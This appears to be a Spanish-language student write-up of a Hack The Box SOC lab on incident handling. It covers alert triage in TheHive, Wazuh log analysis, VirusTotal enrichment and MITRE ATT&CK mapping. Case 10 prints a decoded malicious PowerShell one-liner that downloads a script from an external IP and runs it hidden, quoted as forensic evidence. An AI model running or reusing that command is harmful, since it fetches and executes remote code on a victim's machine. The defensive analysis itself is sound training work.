# 01 - Proceso de Gestión de Incidentes (Incident Handling Process)

## 1. Nombre del módulo
**Proceso de Gestión de Incidentes** (*Incident Handling Process*) — **Hack The Box Academy (SOC Analyst Path)**.

---

## 2. Descripción general
Este módulo aborda la gestión integral de alertas e incidentes de seguridad desde la perspectiva de un analista SOC. A lo largo de los ejercicios prácticos se ejecutaron flujos reales de triaje, asignación de casos en una plataforma SIRP (*Security Incident Response Platform*), análisis de registros de eventos exportados de un SIEM/EDR, enriquecimiento de indicadores de compromiso (IoC) mediante inteligencia de amenazas externa y correlación de técnicas adversarias con el marco **MITRE ATT&CK**.

---

## 3. Objetivos de aprendizaje
* Comprender y aplicar el ciclo de vida de la gestión y triaje de alertas e incidentes de seguridad.
* Operar una plataforma de gestión de casos (**TheHive**) para revisar, asignar, documentar y enriquecer alertas activas.
* Analizar registros de eventos exportados desde **Wazuh** para identificar compromiso de credenciales, persistencia, movimiento lateral, ejecución sospechosa de PowerShell y exfiltración de datos.
* Correlacionar comportamientos maliciosos con identificadores de reglas y técnicas del marco **MITRE ATT&CK**.
* Enriquecer indicadores sospechosos (direcciones IP y hashes) utilizando fuentes externas de Threat Intelligence (**VirusTotal**).

---

## 4. Conceptos y fundamentos técnicos
* **Triaje y gestión de casos (SIRP):** Proceso de recepción, asignación y documentación estructurada de alertas para mantener trazabilidad durante una investigación.
* **Acceso a credenciales (Credential Dumping):** Técnicas orientadas a extraer secretos de memoria o almacenes del sistema operativo, como el acceso al proceso `LSASS` (`T1003.001`) o el abuso de módulos de credenciales como `VaultCli.dll` (`T1555`).
* **Telemetría de Windows y Sysmon:** Uso de identificadores de eventos clave (como el **Event ID 4688** para creación de procesos y seguimiento de procesos padre/hijo) para reconstruir la cadena de ejecución.
* **Mecanismos de persistencia y ejecución remota:** Identificación de binarios asociados a ejecución remota de servicios y mantenimiento de acceso en endpoints (como `PSEXESVC.exe`).
* **Ofuscación en PowerShell:** Inspección y decodificación de comandos codificados para revelar infraestructura de comando y control (C2) o descargas maliciosas y determinar el contexto de usuario comprometido.
* **Enriquecimiento de IoCs (Threat Intelligence):** Validación de reputación, geolocalización (WHOIS) y archivos relacionados (*Files Referring*) asociados a direcciones IP externas sospechosas.

---

## 5. Herramientas utilizadas
* **TheHive:** Plataforma de respuesta a incidentes utilizada para consultar alertas, asignarse casos, revisar reglas y agregar comentarios de enriquecimiento.
* **Wazuh (Logs exportados):** Fuente de telemetría de endpoints y eventos de seguridad analizados mediante paquetes de exportación (`wazuh_export.zip` y `logs-wazuh.zip`).
* **VirusTotal:** Plataforma de inteligencia de amenazas empleada para investigar reputación de direcciones IP, registros WHOIS y binarios vinculados.
* **MITRE ATT&CK:** Marco de referencia utilizado para clasificar tácticas y técnicas detectadas en las alertas.

---

## 6. Entorno de laboratorio
* **Plataforma de acceso:** **Pwnbox** de Hack The Box Academy (entorno de laboratorio basado en la nube).
* **Componentes investigados:** Instancia web de TheHive, archivos comprimidos de logs exportados desde Wazuh (`wazuh_export.zip` y `logs-wazuh.zip`) y consultas externas en VirusTotal.

---

## 7. Procedimientos realizados paso a paso
1. **Triaje y gestión de alertas en TheHive:**
   * Consulta de alertas específicas por referencia e identificador de regla (incluyendo alertas de acceso a `LSASS` y carga del módulo `VaultCli.dll`).
   * Asignación formal de alertas de ejecución de herramientas de volcado de credenciales (*Mimikatz*) para su revisión.
   * Extracción de artefactos clave desde la descripción y resumen de las alertas (hashes MD5, cuentas de usuario involucradas e identificadores de técnicas MITRE ATT&CK).
   * Documentación de hallazgos mediante comentarios dentro de las alertas abiertas (como el caso de inicio de sesión administrativo en ManageEngine Web Console).
---
2. **Enriquecimiento de indicadores en VirusTotal:**
   * Búsqueda de direcciones IP externas extraídas de los comentarios y alertas de TheHive.
   * Revisión de la pestaña *Relations / Files Referring* para identificar ejecutables maliciosos asociados a la infraestructura externa.
   * Consulta de registros *WHOIS Lookup* para determinar la ubicación geográfica de direcciones IP sospechosas.

3. **Análisis de registros exportados de Wazuh:**
   * Descarga y extracción de los paquetes de logs `wazuh_export.zip` y `logs-wazuh.zip`.
   * Filtrado de eventos correspondientes a creación de procesos (**Event ID 4688**) para rastrear el proceso padre responsable de ejecutar herramientas de extracción de credenciales.
   * Búsqueda de indicadores de persistencia en hosts específicos (revisión del campo `imagePath` en el equipo `DB01`).
   * Rastreo de intentos de acceso a recursos compartidos de red (`\\fs01\projects`) para identificar cuentas implicadas.
   * Detección de actividad de exfiltración mediante la correlación de transferencias de archivos (`diagnostics_data.zip`) hacia direcciones IP externas.
   * Identificación y decodificación de un comando ofuscado de PowerShell dentro de `logs-wazuh.zip` para extraer la dirección IP remota contactada y la cuenta de dominio que ejecutó la instrucción.

---

## 8. Comandos utilizados y explicación de su funcionamiento
*(Sección pendiente de detallar con los comandos específicos ejecutados en la terminal de Pwnbox para la extracción de archivos `.zip`, filtrado de registros de Wazuh y decodificación de PowerShell).*

---

## 9. Análisis de eventos, alertas o evidencias encontradas

| Categoría de Investigación | Fuente Analizada | Hallazgo / Artefacto Observado | Relevancia en el Incidente |
| :--- | :--- | :--- | :--- |
| **Acceso a Credenciales (LSASS)** | TheHive (Alerta `67c202`) | Detección de acceso al proceso LSASS mapeada a técnica de *Credential Dumping*. | Confirma intento de extracción de credenciales en memoria. |
| **Ejecución de Mimikatz** | TheHive | Ejecución de herramienta de extracción de credenciales bajo una cuenta de servicio de dominio. | Permite identificar el contexto de privilegios comprometido. |
| **Abuso de almacén de credenciales** | TheHive (Regla `92153`) | Actividad anómala vinculada al módulo `VaultCli.dll` junto con su hash MD5 asociado. | Indica posible recolección de credenciales almacenadas en Windows Vault. |
| **Proceso padre sospechoso** | Wazuh (`wazuh_export.zip`) | Evento **4688** que vincula un navegador web como proceso padre de una herramienta de volcado de credenciales. | Evidencia el vector inicial de ejecución en el endpoint. |
| **Persistencia en Endpoint** | Wazuh (`wazuh_export.zip`) | Registro de servicio asociado a ejecución remota (`PSEXESVC.exe`) en el host `DB01`. | Señala movimiento lateral o establecimiento de ejecución persistente. |
| **Acceso a recursos compartidos** | Wazuh (`wazuh_export.zip`) | Intento de conexión autenticado hacia el recurso de red `\\fs01\projects`. | Permite rastrear enumeración o movimiento lateral interno. |
| **Exfiltración de datos** | Wazuh (`wazuh_export.zip`) | Transferencia saliente del archivo comprimido `diagnostics_data.zip` hacia una IP externa. | Confirma fuga potencial de información recopilada por el atacante. |
| **Enriquecimiento Threat Intel** | TheHive + VirusTotal | Análisis de IPs externas en alerta de *ManageEngine Web Console*, identificando binarios referenciados y datos WHOIS. | Permite vincular la infraestructura atacante con malware conocido y atribución geográfica. |
| **Ejecución de PowerShell ofuscado** | Wazuh (`logs-wazuh.zip`) | Comando codificado ejecutado por una cuenta de servicio que apunta a una dirección IP externa. | Revela comunicación C2 o descarga de payload adicional. |

---

## 10. Problemas encontrados y cómo fueron solucionados

* **Correlación de eventos dispersos en exportaciones de Wazuh (`wazuh_export.zip` y `logs-wazuh.zip`):** Al analizar grandes volúmenes de registros en formato plano/JSON, identificar la relación entre procesos padre e hijo (`Event ID 4688`) y cuentas de servicio requería filtrar ruido operativo. Se solucionó aislando los campos clave (`ParentProcessName`, `imagePath`, `SubjectUserName`) y correlacionando las marcas de tiempo con las alertas previas de TheHive.
* **Ofuscación de comandos maliciosos en PowerShell:** El comando ejecutado por `CORP\svc-update` se encontraba codificado en Base64 (`-EncodedCommand`), impidiendo su lectura directa en los registros. Se resolvió extrayendo la carga útil y aplicando decodificación mediante **CyberChef** (`From Base64`), revelando el script descargador (`deploy-definitions.ps1`) y la IP externa de infraestructura maliciosa (`198.51.100.24`).
* **Estandarización y renderizado de evidencias técnicas en GitHub:** Durante la documentación en Markdown, los nombres de archivos con espacios o caracteres especiales impedían la visualización directa de las capturas. Se solucionó estableciendo una convención estricta de nomenclatura en minúsculas con guiones (`01-...png` a `11-...png`) dentro de `./Evidencias/`.
---

## 11. Desarrollo de Casos Prácticos y Evidencias Técnicas
### Caso 1: Triaje y clasificación MITRE ATT&CK de acceso a LSASS (Alerta `67c202`)
* **Fuente analizada:** Consola de gestión de casos **TheHive** (Alerta ref. `67c202`).
* **Análisis técnico:** Se filtró en TheHive la alerta con referencia `67c202`, generada por un intento de acceso anómalo al proceso `lsass.exe`. Al inspeccionar los metadatos y etiquetas de detección, se confirmó su mapeo con la sub-técnica **`T1003.001`** (*OS Credential Dumping: LSASS Memory*) de **MITRE ATT&CK**.

![Alerta 67c202](./Evidencias/01-thehive-alerta-lsass.png)

### Caso 2: Asignación de alerta y atribución de ejecución de Mimikatz

* **Fuente analizada:** Consola de gestión de casos **TheHive** (Alerta de detección de Mimikatz).
* **Procedimiento y análisis técnico:**
  Se tomó propiedad de la alerta correspondiente a la ejecución de **Mimikatz** asignándola al usuario analista en **TheHive** para iniciar su triaje formal. Al revisar la descripción detallada y el resumen ejecutivo del evento, se identificó la cuenta de servicio bajo la cual se ejecutó la herramienta de extracción de credenciales: **`insight\svc_deployer`**. Determinar el contexto de usuario (`dominio\usuario`) es un paso crítico en la respuesta a incidentes, ya que permite delimitar si se trata de una cuenta privilegiada o de despliegue automatizado comprometida, y orienta la contención inmediata (restablecimiento de credenciales, revisión de sesiones activas y auditoría de movimientos laterales asociados a dicha identidad).

![Asignación de alerta Mimikatz y cuenta involucrada en TheHive](./Evidencias/02-thehive-asignacion-mimikatz.png)

### Caso 3: Extracción de Indicadores de Compromiso (Hash MD5) en alerta de `VaultCli.dll` (Regla `92153`)

* **Fuente analizada:** Consola de gestión de casos **TheHive** (Alerta asociada a la regla `92153`).
* **Procedimiento y análisis técnico:**
  Se localizó y revisó en **TheHive** la alerta vinculada a la regla **`92153`**, disparada por actividad anómala relacionada con el módulo **`VaultCli.dll`** (*Windows Credential Vault Client Library*). Este componente del sistema operativo gestiona el acceso al Administrador de Credenciales de Windows (*Windows Vault*), por lo que su invocación o carga sospechosa suele asociarse a intentos de recolección de contraseñas almacenadas. Al inspeccionar los observables y metadatos técnicos de la alerta, se extrajo el hash criptográfico **MD5** asociado al artefacto implicado: **`FCDE97D37B7C0CADB3BC71267BEB5405`**. Documentar este hash como Indicador de Compromiso (IoC) permite realizar búsquedas retrospectivas (*threat hunting*) en otros endpoints mediante el SIEM/EDR y verificar su reputación en plataformas de inteligencia de amenazas.

![Detalle de alerta regla 92153 y hash MD5 de VaultCli.dll en TheHive](./Evidencias/03-thehive-regla-vaultcli-md5.png)

### Caso 4: Trazabilidad de ejecución mediante Event ID 4688 en registros exportados de Wazuh

* **Fuente analizada:** Registros de eventos de seguridad de Windows exportados desde **Wazuh** (`wazuh_export.zip` / Event ID `4688`).
* **Análisis técnico:** Se descomprimió y analizó el paquete de telemetría exportado desde **Wazuh** filtrando los registros correspondientes al **Event ID `4688`** (*A new process has been created*) vinculados con actividad de extracción de credenciales (*credential dumping*). Al correlacionar la cadena de creación de procesos (*Parent-Child Process Relationship*) dentro del evento sospechoso, se identificó como proceso padre (`ParentProcessName` / `Creator Process Name`) el ejecutable **`C:\Program Files\Mozilla Firefox\firefox.exe`**. Detectar que un navegador web actúa como proceso creador de una herramienta ofensiva indica un probable vector inicial basado en descarga maliciosa (*drive-by download*), ejecución de carga útil desde el navegador o explotación del cliente web, permitiendo acotar el origen del compromiso en el endpoint afectado.

![Trazabilidad de proceso padre en Event ID 4688 dentro de los logs de Wazuh](./Evidencias/04-wazuh-eventid-4688-parent-process.png)

### Caso 5: Identificación de mecanismo de persistencia en el host `DB01` (`PSEXESVC.exe`)

* **Fuente analizada:** Registros de eventos de seguridad y sistema exportados desde **Wazuh** (Host `DB01`).
* **Análisis técnico:** Se filtraron los eventos de telemetría asociados a la creación o instalación de nuevos servicios del sistema (como el **Event ID `7045`** / **`4697`**) para detectar técnicas de persistencia y ejecución remota. Al inspeccionar los registros correspondientes al servidor **`DB01`**, se identificó el registro de un servicio cuyo campo **`imagePath`** apunta al binario **`C:\Windows\PSEXESVC.exe`**. La instalación del ejecutable de servicio de **PsExec** en el directorio del sistema confirma el despliegue de herramientas de administración remota para movimiento lateral o ejecución persistente de comandos con privilegios de sistema (`NT AUTHORITY\SYSTEM`), representando un hallazgo crítico que exige la detención y eliminación del servicio, el bloqueo del binario y la auditoría inmediata de las cuentas empleadas para el acceso remoto a `DB01`.

![Evidencia de persistencia mediante servicio PSEXESVC.exe en el host DB01](./Evidencias/05-wazuh-persistencia-db01-psexesvc.png)

### Caso 6: Detección de exfiltración de datos hacia servidor externo (`93.184.216.34`)

* **Fuente analizada:** Registros de red y telemetría de salida exportados desde **Wazuh** (Tráfico saliente / carga de archivos).
* **Análisis técnico:** Se auditaron los registros de conexiones salientes y transferencias de archivos para identificar posibles fugas de información (*Exfiltration Over Web Service* / *Exfiltration Over Alternative Protocol* — **MITRE ATT&CK `T1041` / `T1567`**). Al rastrear el envío del archivo comprimido **`diagnostics_data.zip`**, se determinó que la carga útil fue transmitida hacia la dirección IP pública externa **`93.184.216.34`**. La identificación de este Indicador de Compromiso (IoC) de red resulta fundamental para la fase de contención, permitiendo aplicar bloqueos inmediatos en el firewall perimetral/proxy, revisar si otros hosts internos establecieron comunicación con dicha IP y evaluar el alcance de los datos comprometidos dentro del paquete empaquetado.

![Evidencia de exfiltración de diagnostics_data.zip hacia la IP 93.184.216.34](./Evidencias/06-wazuh-exfiltracion-ip-externa.png)

### Caso 7: Detección de intento de acceso a recurso compartido (`\\fs01\projects`) por `svc_admin`

* **Fuente analizada:** Registros de auditoría de acceso a objetos y recursos compartidos de Windows exportados desde **Wazuh** (Event ID `5140` / `5145`).
* **Análisis técnico:** Se revisaron los registros de auditoría de recursos compartidos de red para identificar intentos de descubrimiento interno y movimiento lateral (*SMB/Windows Admin Shares* / *Network Share Discovery* — **MITRE ATT&CK `T1021.002` / `T1135`**). Al inspeccionar las solicitudes dirigidas al recurso compartido **`\\fs01\projects`**, se identificó que el intento de conexión fue realizado utilizando la cuenta **`svc_admin`**. El uso de una cuenta de servicio con privilegios administrativos para explorar carpetas compartidas de proyectos representa un fuerte indicio de reconocimiento interno o enumeración previa a la recolección de información sensible, requiriendo verificar la legitimidad de la sesión, auditar los permisos del recurso en `fs01` y monitorear la actividad reciente de `svc_admin` en el dominio.

![Evidencia de intento de conexión de svc_admin al recurso compartido \\fs01\projects](./Evidencias/07-wazuh-acceso-recurso-fs01-projects.png)

### Caso 8: Enriquecimiento de IoC en VirusTotal y documentación de hallazgos (`[InsightNexus] Admin Login via ManageEngine Web Console`)

* **Fuente analizada:** Consola de gestión de casos **TheHive** (Alerta `[InsightNexus] Admin Login via ManageEngine Web Console`) y plataforma **VirusTotal**.
* **Análisis técnico:** Se revisó en **TheHive** la alerta correspondiente a un inicio de sesión administrativo en la consola web de **ManageEngine**, extrayendo de los comentarios del caso la dirección IP externa sospechosa con prefijo `203.x.x.x`. Posteriormente, se realizó el enriquecimiento del Indicador de Compromiso (*Threat Intelligence Enrichment*) consultando dicha IP en **VirusTotal**. Al inspeccionar la pestaña de relaciones (*Relations*) dentro de la sección de **Archivos que hacen referencia** (*Referrer Files*), se identificó el binario malicioso asociado **`MangoJava.exe`**. Finalmente, se documentaron los hallazgos obtenidos como un comentario formal dentro de la alerta en TheHive para dejar trazabilidad de la infraestructura maliciosa vinculada al acceso administrativo.

![Enriquecimiento en VirusTotal y artefacto MangoJava.exe vinculado a la IP de ManageEngine](./Evidencias/08-virustotal-manageengine-mangojava1.png)

![Comentario de enriquecimiento registrado en TheHive](./Evidencias/08-virustotal-manageengine-mangojava2.png)

### Caso 9: Enriquecimiento WHOIS y atribución geográfica de IP externa en VirusTotal (`198.x.x.x`)

* **Fuente analizada:** Plataforma de inteligencia de amenazas **VirusTotal** (Pestaña *Details* / Registro *WHOIS*) y alerta asociada en **TheHive**.
* **Análisis técnico:** Se extrajo la dirección IP externa con prefijo **`198.x.x.x`** involucrada en el incidente y se inspeccionaron sus metadatos de registro dentro de la pestaña **Details** en **VirusTotal**. Al analizar la respuesta de la consulta **WHOIS** (*Whois Lookup*), se determinó que la infraestructura de red asignada a dicha dirección IP se encuentra registrada y geolocalizada en la ciudad de **`Los Angeles`**. Verificar los datos WHOIS (ciudad, ASN, bloque CIDR y organización proveedora) permite contextualizar el origen de la infraestructura utilizada por el atacante, distinguir entre proveedores de alojamiento cloud/VPN y redes legítimas de socios comerciales, y enriquecer el perfil de amenaza dentro del reporte del caso.

![Consulta WHOIS en VirusTotal mostrando la ciudad Los Angeles para la IP 198.x.x.x](./Evidencias/09-virustotal-whois-los-angeles1.png)

![Segunda evidencia complementaria del Caso 9](./Evidencias/09-virustotal-whois-los-angeles2.png)

### Caso 10: Decodificación de comando PowerShell ofuscado (Base64) y extracción de infraestructura C2 (`198.51.100.24`)

* **Fuente analizada:** Registros exportados desde **Wazuh** (`logs-wazuh.zip`) y herramienta de análisis **CyberChef**.
* **Análisis técnico:** Se inspeccionaron los registros contenidos en **`logs-wazuh.zip`** hasta localizar la ejecución de un comando de **PowerShell** codificado en **Base64** (`-EncodedCommand` / `-enc`), técnica utilizada frecuentemente para evadir detecciones basadas en firmas de texto plano (**MITRE ATT&CK `T1059.001`** — *Command and Scripting Interpreter: PowerShell* y **`T1027`** — *Obfuscated Files or Information*). Se extrajo la cadena codificada (`SUVYIChOZXctT2JqZWN0...`) y se decodificó mediante la receta **From Base64** en **CyberChef**, revelando la siguiente instrucción maliciosa en texto claro:

  ```powershell
  IEX (New-Object System.Net.WebClient).DownloadString('[http://198.51.100.24/defender/deploy-definitions.ps1](http://198.51.100.24/defender/deploy-definitions.ps1)'); Start-Process powershell -ArgumentList '-NoProfile -WindowStyle Hidden -File C:\Windows\Temp\deploy-definitions.ps1'
![Registro del comando PowerShell codificado en logs-wazuh.zip](./Evidencias/10-wazuh-log-powershell-1.png)
![Decodificación del comando PowerShell en Base64 mediante CyberChef mostrando la IP 198.51.100.24](./Evidencias/10-wazuh-log-powershell-2.png)

### Caso 11: Atribución de cuenta de dominio en la ejecución de PowerShell ofuscado (`CORP\svc-update`)

* **Fuente analizada:** Registros de eventos de seguridad exportados desde **Wazuh** (`logs-wazuh.zip`).
* **Análisis técnico:** Continuando con la investigación del comando de **PowerShell** codificado en Base64 localizado en **`logs-wazuh.zip`**, se inspeccionaron los metadatos de contexto de seguridad del evento (`SubjectUserName` / `SubjectDomainName` o `User`) para atribuir la ejecución a una identidad específica dentro del directorio activo. El análisis confirmó que el proceso fue lanzado bajo el contexto de la cuenta de servicio **`CORP\svc-update`**. Identificar que una cuenta destinada a tareas de actualización de software (`svc-update`) está ejecutando descargadores ocultos de PowerShell evidencia un probable compromiso de credenciales de servicio (*Valid Accounts* — **MITRE ATT&CK `T1078`**), lo que exige aislar la cuenta, rotar su contraseña de inmediato y auditar todos los equipos donde tenga privilegios de inicio de sesión o ejecución.

![Atribución de usuario CORP\svc-update en los registros de Wazuh](./Evidencias/11-wazuh-usuario-powershell-corp-svc-update.png)
---

## 12. Conocimientos adquiridos
* Capacidad para gestionar el ciclo completo de una alerta en **TheHive**, desde su asignación hasta el enriquecimiento con inteligencia de amenazas.
* Interpretación práctica de eventos de seguridad de Windows (como **Event ID 4688**) y campos clave en registros de **Wazuh** (`imagePath`, procesos padre/hijo, conexiones de red y recursos compartidos).
* Identificación de indicadores de compromiso (hashes MD5, direcciones IP externas, rutas de binarios) y su correlación con el marco **MITRE ATT&CK**.
* Análisis y decodificación de comandos de PowerShell sospechosos para descubrir infraestructura externa y cuentas comprometidas.

---

## 13. Aplicación de lo aprendido en un entorno SOC real
En un **Centro de Operaciones de Seguridad (SOC Tier 1 / Junior)**, las habilidades practicadas en este módulo se aplican directamente en las operaciones diarias:
* **Triaje y escalamiento:** Evaluar alertas entrantes en un SIRP/SOAR, asignar propiedad del caso y documentar cada hallazgo de forma clara para niveles superiores (Tier 2/IR).
* **Caza básica e investigación de logs:** Inspeccionar telemetría de SIEM/EDR cuando ocurre un incidente de credenciales o movimiento lateral, reconstruyendo qué usuario ejecutó qué proceso y desde qué proceso padre.
* **Enriquecimiento de alertas:** Validar direcciones IP y hashes contra plataformas como VirusTotal antes de solicitar bloqueos en firewall/proxy o aislamiento de endpoints.

---

## 14. Conclusión personal
Completar el módulo **Proceso de Gestión de Incidentes** me permitió conectar la teoría del manejo de incidentes con el flujo real de investigación que ejecuta un analista SOC. Trabajar simultáneamente con una plataforma de gestión de casos como TheHive, registros exportados de Wazuh y fuentes de inteligencia como VirusTotal reforzó mi criterio para analizar evidencias de forma ordenada, correlacionar eventos entre sí y documentar hallazgos técnicos con precisión.
